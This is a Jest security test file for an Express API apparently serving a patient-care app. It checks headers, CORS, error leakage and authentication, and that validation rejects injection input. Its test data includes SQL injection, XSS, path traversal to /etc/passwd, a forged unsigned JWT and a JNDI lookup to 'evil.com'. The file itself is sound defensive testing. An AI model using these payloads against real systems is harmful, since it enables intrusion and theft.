/**
 * Security posture of the HTTP layer.
 *
 * These run in the normal suite rather than as a separate scan because they are
 * fast and because the things they check are exactly the things a refactor
 * removes by accident: a helmet call dropped while reordering middleware, a
 * CORS origin loosened for a debugging session, an error handler that starts
 * echoing stack traces once someone adds a `console.log(err)` next to it.
 */
const request = require('supertest');
const { createHarness } = require('../test-utils/supabaseHarness');
const fixtures = require('../test-utils/fixtures');

const mockHarness = createHarness(fixtures.baseSeed());
jest.mock('../src/services/supabaseService', () => mockHarness);

const app = require('../src/server');

let patientToken;

beforeEach(() => {
    mockHarness.reset(fixtures.baseSeed());
    patientToken = mockHarness.authenticate(fixtures.patient);
});

describe('security headers', () => {
    it('does not advertise the framework', async () => {
        const res = await request(app).get('/api/health');

        expect(res.headers['x-powered-by']).toBeUndefined();
    });

    it('tells browsers not to sniff content types', async () => {
        const res = await request(app).get('/api/health');

        expect(res.headers['x-content-type-options']).toBe('nosniff');
    });

    it('refuses to be framed', async () => {
        const res = await request(app).get('/api/health');

        // Either header is an acceptable way to prevent clickjacking.
        const framing = res.headers['x-frame-options']
            || res.headers['content-security-policy'];
        expect(framing).toBeTruthy();
    });

    it('sets a referrer policy so URLs do not leak to third parties', async () => {
        const res = await request(app).get('/api/health');

        expect(res.headers['referrer-policy']).toBeTruthy();
    });

    it('sets HSTS', async () => {
        const res = await request(app).get('/api/health');

        expect(res.headers['strict-transport-security']).toMatch(/max-age=\d+/);
    });

    it('gives every response a request id for tracing', async () => {
        const res = await request(app).get('/api/health');

        expect(res.headers['x-request-id']).toMatch(/^[0-9a-f-]{36}$/);
    });

    it('gives different requests different ids', async () => {
        const a = await request(app).get('/api/health');
        const b = await request(app).get('/api/health');

        expect(a.headers['x-request-id']).not.toBe(b.headers['x-request-id']);
    });
});

describe('CORS', () => {
    it('allows the configured origin', async () => {
        const res = await request(app)
            .get('/api/health')
            .set('Origin', 'http://localhost:5173');

        expect(res.status).toBe(200);
        expect(res.headers['access-control-allow-origin']).toBe('http://localhost:5173');
    });

    it.each([
        'https://evil.example.com',
        'http://localhost:5174',
        'null',
        'http://localhost.evil.com'
    ])('rejects the unlisted origin %s', async (origin) => {
        const res = await request(app).get('/api/health').set('Origin', origin);

        expect(res.status).toBe(403);
    });

    it('allows a request with no Origin, so server-to-server calls still work', async () => {
        const res = await request(app).get('/api/health');

        expect(res.status).toBe(200);
    });

    it('does not reflect credentials back to a denied origin', async () => {
        const res = await request(app)
            .get('/api/health')
            .set('Origin', 'https://evil.example.com');

        expect(res.headers['access-control-allow-origin']).toBeUndefined();
    });
});

describe('error responses', () => {
    it('does not leak a stack trace on a 404', async () => {
        const res = await request(app).get('/api/definitely-not-a-route');

        expect(res.status).toBe(404);
        expect(JSON.stringify(res.body)).not.toMatch(/at .*\(.*:\d+:\d+\)/);
        expect(res.body).not.toHaveProperty('stack');
    });

    it('returns JSON rather than an HTML error page', async () => {
        const res = await request(app).get('/api/definitely-not-a-route');

        expect(res.headers['content-type']).toMatch(/application\/json/);
        expect(res.body.code).toBe('NOT_FOUND');
    });

    it('does not reveal whether a protected route exists to an anonymous caller', async () => {
        const real = await request(app).get('/api/people');
        const fake = await request(app).get('/api/people-not-real');

        // The real route must 401 before it 404s, so an unauthenticated
        // attacker cannot map the API surface by status code alone.
        expect(real.status).toBe(401);
        expect(fake.status).toBe(404);
    });
});

describe('request size limits', () => {
    it('rejects a JSON body over the 1MB cap', async () => {
        const res = await request(app)
            .post('/api/auth/login')
            .set('Content-Type', 'application/json')
            .send({ email: 'a@b.com', password: 'x'.repeat(2 * 1024 * 1024) });

        expect(res.status).toBeGreaterThanOrEqual(400);
        expect(res.status).not.toBe(200);
    });

    it('rejects malformed JSON without crashing', async () => {
        const res = await request(app)
            .post('/api/auth/login')
            .set('Content-Type', 'application/json')
            .send('{"email": "a@b.com", broken');

        expect(res.status).toBeGreaterThanOrEqual(400);
        expect(res.status).toBeLessThan(500);
    });
});

describe('authentication cannot be bypassed', () => {
    const PROTECTED = [
        ['get', '/api/people'],
        ['get', '/api/patients'],
        ['get', '/api/profile'],
        ['get', '/api/medications'],
        ['get', '/api/objects'],
        ['get', '/api/voice/intents'],
        ['post', '/api/sos'],
        ['post', '/api/upload/signed-url']
    ];

    it.each(PROTECTED)('%s %s requires a token', async (method, path) => {
        const res = await request(app)[method](path);

        expect(res.status).toBe(401);
    });

    it.each([
        ['a bare token with no scheme', 'some-token'],
        ['the wrong scheme', 'Basic dXNlcjpwYXNz'],
        ['an empty bearer', 'Bearer '],
        ['a bearer with only spaces', 'Bearer    '],
        ['a forged JWT-looking string', 'Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.']
    ])('rejects %s', async (_label, authorization) => {
        const res = await request(app)
            .get('/api/people')
            .set('Authorization', authorization);

        expect(res.status).toBe(401);
    });

    it('does not accept a token passed in the query string', async () => {
        const res = await request(app).get(`/api/people?access_token=${patientToken}`);

        expect(res.status).toBe(401);
    });
});

describe('injection-shaped input is rejected by validation, not the database', () => {
    it.each([
        ["' OR '1'='1", 'a classic SQL injection'],
        ['1; DROP TABLE profiles;--', 'a stacked statement'],
        ['<script>alert(1)</script>', 'an XSS payload'],
        ['../../../etc/passwd', 'a path traversal'],
        ['${jndi:ldap://evil.com/a}', 'a JNDI lookup'],
        ['{{7*7}}', 'a template expression']
    ])('rejects %s (%s) in a uuid path parameter', async (payload) => {
        const res = await request(app)
            .get(`/api/geofence/zones/${encodeURIComponent(payload)}`)
            .set('Authorization', `Bearer ${patientToken}`);

        expect(res.status).toBe(422);
    });

    it('does not echo an injection payload back in the error body', async () => {
        const payload = '<script>alert(1)</script>';
        const res = await request(app)
            .get(`/api/geofence/zones/${encodeURIComponent(payload)}`)
            .set('Authorization', `Bearer ${patientToken}`);

        expect(res.text).not.toContain('<script>');
    });
});

describe('sensitive values never reach a response', () => {
    it('the health check publishes nothing about configuration', async () => {
        const res = await request(app).get('/api/health');
        const body = JSON.stringify(res.body).toLowerCase();

        for (const secret of ['service_role', 'secret', 'password', 'invite', 'anon_key']) {
            expect(body).not.toContain(secret);
        }
    });

    it('an error response carries no environment values', async () => {
        const res = await request(app).get('/api/definitely-not-a-route');
        const body = JSON.stringify(res.body);

        expect(body).not.toContain(process.env.SUPABASE_SERVICE_ROLE_KEY || '__unset__');
        expect(body).not.toContain('supabase.co');
    });
});
